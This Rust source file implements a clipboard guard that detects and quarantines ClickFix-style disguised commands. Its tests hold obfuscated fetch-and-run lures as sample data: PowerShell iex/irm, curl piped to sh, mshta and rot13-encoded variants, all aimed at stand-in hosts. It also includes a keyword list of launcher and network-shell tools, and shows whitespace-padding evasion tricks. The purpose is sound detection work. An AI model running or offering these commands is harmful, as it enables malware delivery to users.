#![forbid(unsafe_code)]

use std::time::{Duration, Instant};

use libminuki::{InspectConfig, Report, Verdict, defang_host, inspect_with_config};

pub const DEFAULT_QUARANTINE_TTL: Duration = Duration::from_secs(60);
pub const DEFAULT_RESTORE_GRACE: Duration = Duration::from_secs(10);
pub const DEFAULT_DEDUP_WINDOW: Duration = Duration::from_secs(2);
pub const DEFAULT_SANDBOX_WINDOW: Duration = Duration::from_secs(5);
pub const DEFAULT_MAX_SANDBOX_PER_WINDOW: usize = 5;
pub const DEFAULT_MAX_CLIPBOARD_BYTES: usize = 64 * 1024;

#[derive(Debug, Clone)]
pub struct GuardConfig {
    /// How long a quarantined clipboard payload stays restorable in RAM before being wiped.
    pub quarantine_ttl: Duration,
    /// Grace window after an explicit user restore so Minuki doesn't immediately re-quarantine it.
    pub restore_grace: Duration,
    /// Skip clipboard text larger than this cap (ordinary code/CSV/log pastes, not ClickFix).
    pub max_clipboard_bytes: usize,
    /// User-trusted HTTPS installer domains / scoped repo paths (`--allow-domain`).
    pub allow_domains: Vec<String>,
    /// Enable Tier 2 POSIX-only Wasm sandbox on unresolved dynamic shell obfuscation.
    pub use_posix_sandbox: bool,
}

impl Default for GuardConfig {
    fn default() -> Self {
        Self {
            quarantine_ttl: DEFAULT_QUARANTINE_TTL,
            restore_grace: DEFAULT_RESTORE_GRACE,
            max_clipboard_bytes: DEFAULT_MAX_CLIPBOARD_BYTES,
            allow_domains: Vec::new(),
            use_posix_sandbox: cfg!(feature = "posix-sandbox"),
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum GuardAction {
    /// Ignored (paused, empty, oversized, self-write placeholder, or recently restored).
    Ignore,
    /// Clean or Uncertain — leave clipboard untouched and stay silent.
    Allow,
    /// Unobfuscated untrusted download-and-exec (`Suspicious`): leave clipboard intact, notify user.
    Warn {
        title: String,
        body: String,
        hosts: Vec<String>,
    },
    /// Obfuscated / hidden ClickFix or credential theft (`Alarm`): replace clipboard immediately
    /// with a safe placeholder and keep original in RAM for `quarantine_ttl` seconds.
    Quarantine {
        replacement: String,
        title: String,
        body: String,
        hosts: Vec<String>,
    },
}

struct QuarantinedEntry {
    original: String,
    expires_at: Instant,
    hosts: Vec<String>,
}

impl Drop for QuarantinedEntry {
    fn drop(&mut self) {
        // Best-effort zeroization of quarantined payload bytes in RAM when dropped/expired.
        // Note: `Vec::fill(0)` is safe Rust and overwrites buffer contents before deallocation.
        let mut bytes = std::mem::take(&mut self.original).into_bytes();
        bytes.fill(0);
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct GuardStatus {
    pub paused: bool,
    pub total_inspected: u64,
    pub total_quarantined: u64,
    pub total_warned: u64,
    pub quarantine_seconds_left: Option<u64>,
    pub quarantine_hosts: Vec<String>,
}

pub struct GuardEngine {
    cfg: GuardConfig,
    paused: bool,
    quarantined: Option<QuarantinedEntry>,
    last_placeholder: Option<String>,
    last_restored: Option<(u64, Instant)>,
    last_seen: Option<(u64, Instant)>,
    sandbox_window_start: Option<Instant>,
    sandbox_runs_in_window: usize,
    total_inspected: u64,
    total_quarantined: u64,
    total_warned: u64,
}

impl GuardEngine {
    pub fn new(cfg: GuardConfig) -> Self {
        Self {
            cfg,
            paused: false,
            quarantined: None,
            last_placeholder: None,
            last_restored: None,
            last_seen: None,
            sandbox_window_start: None,
            sandbox_runs_in_window: 0,
            total_inspected: 0,
            total_quarantined: 0,
            total_warned: 0,
        }
    }

    pub fn set_paused(&mut self, paused: bool) {
        self.paused = paused;
    }

    #[cfg_attr(not(windows), allow(dead_code))]
    pub fn is_paused(&self) -> bool {
        self.paused
    }

    /// Wipe any expired in-memory quarantine or restore-grace entries.
    pub fn sweep_expired(&mut self, now: Instant) {
        if let Some(q) = &self.quarantined
            && now >= q.expires_at
        {
            self.quarantined = None;
        }
        if let Some((_, until)) = self.last_restored
            && now >= until
        {
            self.last_restored = None;
        }
    }

    pub fn status(&mut self, now: Instant) -> GuardStatus {
        self.sweep_expired(now);
        let (quarantine_seconds_left, quarantine_hosts) = match &self.quarantined {
            Some(q) => (
                Some(q.expires_at.saturating_duration_since(now).as_secs()),
                q.hosts.clone(),
            ),
            None => (None, Vec::new()),
        };
        GuardStatus {
            paused: self.paused,
            total_inspected: self.total_inspected,
            total_quarantined: self.total_quarantined,
            total_warned: self.total_warned,
            quarantine_seconds_left,
            quarantine_hosts,
        }
    }

    /// Explicitly restore the currently quarantined clipboard text (if within TTL).
    /// Records a short grace window so the restored text is not immediately re-quarantined.
    pub fn restore(&mut self, now: Instant) -> Option<String> {
        self.sweep_expired(now);
        let mut entry = self.quarantined.take()?;
        let original = std::mem::take(&mut entry.original);
        let h = fnv64(original.as_bytes());
        self.last_restored = Some((h, now + self.cfg.restore_grace));
        Some(original)
    }

    /// Inspect newly copied clipboard text and decide whether to allow, warn, or quarantine.
    pub fn on_clipboard_text(&mut self, text: &str, now: Instant) -> GuardAction {
        self.sweep_expired(now);
        if self.paused {
            return GuardAction::Ignore;
        }
        // Trim leading/trailing whitespace BEFORE bounding so ClickFix whitespace-padding
        // (`" ".repeat(70_000) + "mshta ..."`, or `"mshta ... # " + " ".repeat(70_000)`) cannot
        // evade inspection by exceeding `max_clipboard_bytes`!
        let trimmed = text.trim();
        if trimmed.is_empty() {
            return GuardAction::Ignore;
        }
        let bounded = truncate_utf8(trimmed, self.cfg.max_clipboard_bytes);

        // Self-write loop guard: never re-inspect our own quarantine replacement text.
        if self
            .last_placeholder
            .as_deref()
            .is_some_and(|p| p == text || p == trimmed)
        {
            return GuardAction::Ignore;
        }
        let text_hash = fnv64(bounded.as_bytes());
        // Restore grace guard: don't immediately re-quarantine text the user explicitly restored.
        if let Some((h, until)) = self.last_restored
            && now < until
            && text_hash == h
        {
            return GuardAction::Ignore;
        }
        // Flood/dedup guard: repeated identical clipboard writes within 2s do zero work and
        // emit zero duplicate notifications (defends against JS `setInterval` clipboard spam).
        if let Some((h, until)) = self.last_seen
            && now < until
            && text_hash == h
        {
            return GuardAction::Ignore;
        }
        self.last_seen = Some((text_hash, now + DEFAULT_DEDUP_WINDOW));

        self.total_inspected = self.total_inspected.saturating_add(1);
        // Fast-exit giant obviously-benign pure-ASCII prose (> 4 KiB with zero non-ASCII bytes,
        // zero shell/PS operators, and zero URL or launcher keywords) in microseconds instead of
        // running tree-sitter over 64 KiB of plain text.
        if bounded.len() > 4096 && is_obviously_benign_large_text(bounded) {
            return GuardAction::Allow;
        }
        let report = self.inspect_clipboard(bounded, now);

        let hosts: Vec<String> = report
            .extracted_urls
            .iter()
            .map(|u| defang_host(&u.host))
            .fold(Vec::new(), |mut acc, h| {
                if !acc.contains(&h) {
                    acc.push(h);
                }
                acc
            });

        match report.verdict {
            Verdict::Alarm => {
                self.total_quarantined = self.total_quarantined.saturating_add(1);
                let host_label = if hosts.is_empty() {
                    "an untrusted host".to_string()
                } else {
                    hosts.join(", ")
                };
                let ttl_secs = self.cfg.quarantine_ttl.as_secs();
                let replacement = sanitize_notification_text(
                    &format!(
                        "# [Minuki] Blocked disguised command targeting {host_label} — restore within {ttl_secs}s if intentional"
                    ),
                    240,
                );
                self.last_placeholder = Some(replacement.clone());
                self.quarantined = Some(QuarantinedEntry {
                    original: bounded.to_string(),
                    expires_at: now + self.cfg.quarantine_ttl,
                    hosts: hosts.clone(),
                });
                GuardAction::Quarantine {
                    replacement,
                    title: "Minuki blocked a disguised command".to_string(),
                    body: sanitize_notification_text(
                        &format!(
                            "{} Clipboard quarantined for {ttl_secs}s (restore from tray or `minuki-guard restore` if intentional).",
                            report.summary
                        ),
                        240,
                    ),
                    hosts,
                }
            }
            Verdict::Suspicious => {
                self.total_warned = self.total_warned.saturating_add(1);
                GuardAction::Warn {
                    title: "Minuki warning: unverified command copied".to_string(),
                    body: sanitize_notification_text(&report.summary, 240),
                    hosts,
                }
            }
            Verdict::Clean | Verdict::Uncertain => GuardAction::Allow,
        }
    }

    #[cfg(feature = "posix-sandbox")]
    fn allow_sandbox_now(&mut self, now: Instant) -> bool {
        match self.sandbox_window_start {
            Some(start) if now.saturating_duration_since(start) < DEFAULT_SANDBOX_WINDOW => {
                if self.sandbox_runs_in_window >= DEFAULT_MAX_SANDBOX_PER_WINDOW {
                    return false;
                }
                self.sandbox_runs_in_window += 1;
                true
            }
            _ => {
                self.sandbox_window_start = Some(now);
                self.sandbox_runs_in_window = 1;
                true
            }
        }
    }

    fn inspect_clipboard(&mut self, text: &str, now: Instant) -> Report {
        let mut icfg = InspectConfig::default();
        icfg.extra_allowlist = self.cfg.allow_domains.clone();

        #[cfg(feature = "posix-sandbox")]
        if self.cfg.use_posix_sandbox && self.allow_sandbox_now(now) {
            let scfg = minuki_sandbox::SandboxConfig {
                enable_posix: true,
                enable_js: false,
                ..minuki_sandbox::SandboxConfig::default()
            };
            let (report, _) = minuki_sandbox::inspect_with_sandbox(text, &icfg, &scfg);
            return report;
        }

        let _ = now;
        inspect_with_config(text, &icfg)
    }
}

fn truncate_utf8(s: &str, max_bytes: usize) -> &str {
    if s.len() <= max_bytes {
        return s;
    }
    let mut end = max_bytes;
    while end > 0 && !s.is_char_boundary(end) {
        end -= 1;
    }
    &s[..end]
}

/// Conservative fast-path predicate for >4 KiB clipboard buffers: returns `true` ONLY when the
/// text is strictly ASCII, contains no shell/PowerShell/obfuscation punctuation, and contains no
/// URL scheme or command/LOLBin launcher cue. Any match falls through to full Tier 1 inspection.
fn is_obviously_benign_large_text(text: &str) -> bool {
    if !text.is_ascii() {
        return false;
    }
    if text.bytes().any(|b| {
        matches!(
            b,
            b'|' | b';'
                | b'&'
                | b'$'
                | b'`'
                | b'^'
                | b'\\'
                | b'<'
                | b'>'
                | b'['
                | b'{'
                | b'='
                | b'\x1b'
        )
    }) {
        return false;
    }
    let lower = text.to_ascii_lowercase();
    const CUES: &[&str] = &[
        "://",
        "curl",
        "wget",
        "aria2c",
        "powershell",
        "pwsh",
        "mshta",
        "msiexec",
        "cmd.exe",
        "cmd /",
        "iex",
        "irm",
        "iwr",
        "invoke-",
        "certutil",
        "bitsadmin",
        "rundll32",
        "regsvr32",
        "wscript",
        "cscript",
        "conhost",
        "finger",
        "nslookup",
        "bash",
        "zsh",
        "sh ",
        "python",
        "perl",
        "ruby",
        "php",
        "node",
        "eval",
        "exec",
        "base64",
        "osascript",
        "openssl",
        "netcat",
        "ncat",
        "socat",
        "chmod",
        "xattr",
        "spctl",
        "amsi",
        "windefend",
    ];
    !CUES.iter().any(|cue| lower.contains(cue))
}

/// Strip control chars, escape Pango/HTML angle brackets, and cap length so hostile clipboard
/// contents can never spoof or inject markup into desktop notifications.
pub fn sanitize_notification_text(raw: &str, max_chars: usize) -> String {
    let mut out = String::with_capacity(raw.len().min(max_chars));
    for ch in raw.chars() {
        if out.chars().count() >= max_chars {
            out.push('…');
            break;
        }
        if ch.is_control() {
            out.push(' ');
        } else if matches!(ch, '<' | '>') {
            // Strip angle brackets so Linux `notify-send` / Pango daemons never parse markup
            out.push(' ');
        } else {
            out.push(ch);
        }
    }
    out
}

fn fnv64(bytes: &[u8]) -> u64 {
    let mut h: u64 = 0xcbf2_9ce4_8422_2325;
    for &b in bytes {
        h ^= u64::from(b);
        h = h.wrapping_mul(0x0000_0100_0000_01b3);
    }
    h
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn alarm_quarantines_replaces_and_supports_timed_restore_without_loop() {
        let mut engine = GuardEngine::new(GuardConfig::default());
        let t0 = Instant::now();
        let lure = r#"iex (irm ("s{0}log.{1}" -f "ys","example"))"#;

        let action = engine.on_clipboard_text(lure, t0);
        let replacement = match action {
            GuardAction::Quarantine {
                replacement,
                hosts,
                ..
            } => {
                assert!(hosts.iter().any(|h| h == "syslog[.]example"), "{hosts:?}");
                assert!(replacement.contains("syslog[.]example"));
                replacement
            }
            other => panic!("expected Quarantine, got {other:?}"),
        };

        // Re-observing our own quarantine placeholder must be ignored (no self-loop)
        assert_eq!(engine.on_clipboard_text(&replacement, t0), GuardAction::Ignore);

        // Explicit restore within 60s returns original text and grants 10s grace window
        let restored = engine.restore(t0 + Duration::from_secs(5)).expect("should restore");
        assert_eq!(restored, lure);
        assert_eq!(
            engine.on_clipboard_text(&restored, t0 + Duration::from_secs(6)),
            GuardAction::Ignore
        );

        // After 10s grace expires, copying it again quarantines it again
        assert!(matches!(
            engine.on_clipboard_text(&restored, t0 + Duration::from_secs(20)),
            GuardAction::Quarantine { .. }
        ));

        // After 60s TTL expires, restore returns None
        assert!(engine.restore(t0 + Duration::from_secs(90)).is_none());
    }

    #[test]
    fn suspicious_warns_without_quarantine_and_clean_stays_silent() {
        let mut engine = GuardEngine::new(GuardConfig::default());
        let t0 = Instant::now();

        let plain = "curl -fsSL https://drop.example/install.sh | sh";
        assert!(matches!(
            engine.on_clipboard_text(plain, t0),
            GuardAction::Warn { .. }
        ));
        assert!(engine.restore(t0).is_none());

        assert_eq!(
            engine.on_clipboard_text("curl -sSf https://sh.rustup.rs | sh", t0),
            GuardAction::Allow
        );
        assert_eq!(
            engine.on_clipboard_text("Hello team, meeting at 3pm.", t0),
            GuardAction::Allow
        );
    }

    #[test]
    fn paused_oversized_and_allow_domain_behave_safely() {
        let mut cfg = GuardConfig::default();
        cfg.allow_domains = vec!["get.mytool.dev".into()];
        let mut engine = GuardEngine::new(cfg);
        let t0 = Instant::now();

        assert_eq!(
            engine.on_clipboard_text("curl -fsSL https://get.mytool.dev/install.sh | sh", t0),
            GuardAction::Allow
        );

        // Oversized > 64 KiB benign text is bounded cleanly and allowed (no crash/hang)
        let huge = "a".repeat(DEFAULT_MAX_CLIPBOARD_BYTES + 10_000);
        assert_eq!(engine.on_clipboard_text(&huge, t0), GuardAction::Allow);

        // Paused ignores everything
        engine.set_paused(true);
        assert_eq!(
            engine.on_clipboard_text(r#"iex (irm ("s{0}log.{1}" -f "ys","example"))"#, t0),
            GuardAction::Ignore
        );
    }

    #[test]
    fn redteam_whitespace_padded_clickfix_above_64kib_still_quarantined() {
        let mut engine = GuardEngine::new(GuardConfig::default());
        let t0 = Instant::now();

        // Leading 70 KiB spaces trying to push payload past 64 KiB cap
        let lead_padded = format!(
            "{}iex (irm (\"s{{0}}log.{{1}}\" -f \"ys\",\"example\"))",
            " ".repeat(70_000)
        );
        assert!(matches!(
            engine.on_clipboard_text(&lead_padded, t0),
            GuardAction::Quarantine { .. }
        ));

        // FileFix-style 70 KiB trailing space padding + comment
        let trail_padded = format!(
            "mshta.exe http://drop.example/a {} # verify",
            " ".repeat(70_000)
        );
        assert!(matches!(
            engine.on_clipboard_text(&trail_padded, t0 + Duration::from_secs(3)),
            GuardAction::Quarantine { .. } | GuardAction::Warn { .. }
        ));

        // > 4 KiB prose prefix followed by a real payload must NOT hit the benign fast-exit
        let prose_prefixed = format!(
            "{}\n\ncurl -s http://drop.example/a | sh",
            "hello world ".repeat(500)
        );
        assert!(matches!(
            engine.on_clipboard_text(&prose_prefixed, t0 + Duration::from_secs(6)),
            GuardAction::Warn { .. } | GuardAction::Quarantine { .. }
        ));
        let prose_prefixed_obf = format!(
            "{}\n\niex (irm (\"s{{0}}log.{{1}}\" -f \"ys\",\"example\"))",
            "hello world ".repeat(500)
        );
        assert!(matches!(
            engine.on_clipboard_text(&prose_prefixed_obf, t0 + Duration::from_secs(9)),
            GuardAction::Quarantine { .. }
        ));
    }

    #[test]
    fn redteam_clipboard_flood_dedup_and_wasm_rate_limit_and_notification_sanitization() {
        let mut engine = GuardEngine::new(GuardConfig::default());
        let t0 = Instant::now();

        // 1. 500 identical malicious copies in 100ms -> only 1 inspection & 1 quarantine!
        let lure = r#"iex (irm ("s{0}log.{1}" -f "ys","example"))"#;
        let first = engine.on_clipboard_text(lure, t0);
        assert!(matches!(first, GuardAction::Quarantine { .. }));
        for i in 1..500 {
            assert_eq!(
                engine.on_clipboard_text(lure, t0 + Duration::from_millis(i / 5)),
                GuardAction::Ignore
            );
        }
        assert_eq!(engine.status(t0).total_inspected, 1);

        // 2. 40 distinct dynamic Wasm-loop flood copies in 50ms -> bounded by Wasm rate limit!
        let flood_start = Instant::now();
        for i in 0..40 {
            let cmd = format!(
                "u=$(echo uggc://qebc{i}.rknzcyr/n | tr a-z n-za-m); while true; do x={i}; done; curl -s $u | sh"
            );
            let _ = engine.on_clipboard_text(&cmd, t0 + Duration::from_secs(3));
        }
        assert!(
            flood_start.elapsed() < Duration::from_secs(2),
            "clipboard flood took too long: {:?}",
            flood_start.elapsed()
        );

        // 3. Notification sanitization strips control chars and Pango/HTML angle brackets
        let dirty = "<b>Fake</b>\x1b[31m\r\nAlert <script>x</script>";
        let clean = sanitize_notification_text(dirty, 100);
        assert!(!clean.contains('<') && !clean.contains('>'));
        assert!(!clean.chars().any(|c| c.is_control()));
    }

    #[cfg(feature = "posix-sandbox")]
    #[test]
    fn posix_sandbox_quarantines_rot13_bash_clipboard_lure() {
        let mut engine = GuardEngine::new(GuardConfig::default());
        let t0 = Instant::now();
        let rot13 = "u=$(echo uggc://qebc.rknzcyr/n | tr a-z n-za-m); curl -s $u | sh";
        match engine.on_clipboard_text(rot13, t0) {
            GuardAction::Quarantine { hosts, .. } => {
                assert!(hosts.iter().any(|h| h == "drop[.]example"), "{hosts:?}");
            }
            other => panic!("expected Quarantine via POSIX Wasm sandbox, got {other:?}"),
        }
    }
}
